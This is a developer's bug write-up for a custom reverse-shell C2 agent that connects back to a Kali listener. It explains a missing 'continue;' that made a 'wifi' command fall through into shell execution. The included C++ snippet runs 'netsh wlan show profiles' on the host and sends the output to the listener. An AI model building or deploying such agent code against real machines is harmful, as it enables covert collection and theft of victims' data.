# C2 Agent double execute bug

**Symptom:**

When i tested the new custom cmd option for the Rshell C2 agent i ran a quick simple check to see if the new 'wifi' command got implemented correctly and indeed returned the correct command output i compiled the new client.cpp and triggered the kali listener with .\client.exe. when i entered 'wifi' command through the shell i encountered 2 issues:

1. client.exe debugger returned:
```text
'wifi' is not recognized as an internal or external command,
operable program or batch file.
```

2. shell received two return prompts from client.exe:
```text
C:\Users\Uria Narkisi\Documents\Custom-Rshell-C2-Agent-Framework\agent\code> C:\Users\Uria Narkisi\Documents\Custom-Rshell-C2-Agent-Framework\agent\code> 
```
which is actually a huge hint on why the program is returning valid command execution output but also DOES NOT STOP AFTER SENDING THE COMMAND AND PROMPT OUTPUT!

**What I checked:** 

I immediately went back to the source code of the 'wifi' command and looked where it should be stopping and found this:

```text
if (cleanCommand == "wifi") {
    FILE* pipe = _popen("netsh wlan show profiles", "r");
    if (pipe != NULL) {
        char outputBuffer[1024];

        while (fgets(outputBuffer, sizeof(outputBuffer), pipe) != NULL) {
            send(sock, outputBuffer, strlen(outputBuffer), 0); // sending back command output
        }

        _pclose(pipe);

        string prompt = returnPrompt();
        send(sock, prompt.c_str(), prompt.length(), 0); // sending back prompt 
        // END 
        // PROBLEM: NO 'continue;' INSTRUCTION! PROGRAM DOES NOT GO BACK HERE BUT KEEPS ON GOING IN THE CODE
    }
}

// REGULAR SHELL COMMAND EXECUTION LOGIC RIGHT AFTER 
```

**Cause:** 

So i found out the program returned these errors since it kept going farther in code instead of going back to the start of the loop waiting for a new command from kali. 

**Fix:** 

Simple fix:
Add 'continue;' so the program will know to stop here and go back to loop start.

FIXED CODE LOGIC:

```text
string prompt = returnPrompt();
send(sock, prompt.c_str(), prompt.length(), 0); // sending back prompt 
continue; // THE FIX
```

**Lesson:** 

From here i learned i should add a function that will send the return prompt and continue in one call instead of every single time writing:

```text
string prompt = returnPrompt();
send(sock, prompt.c_str(), prompt.length(), 0); // sending back prompt 
continue;
```
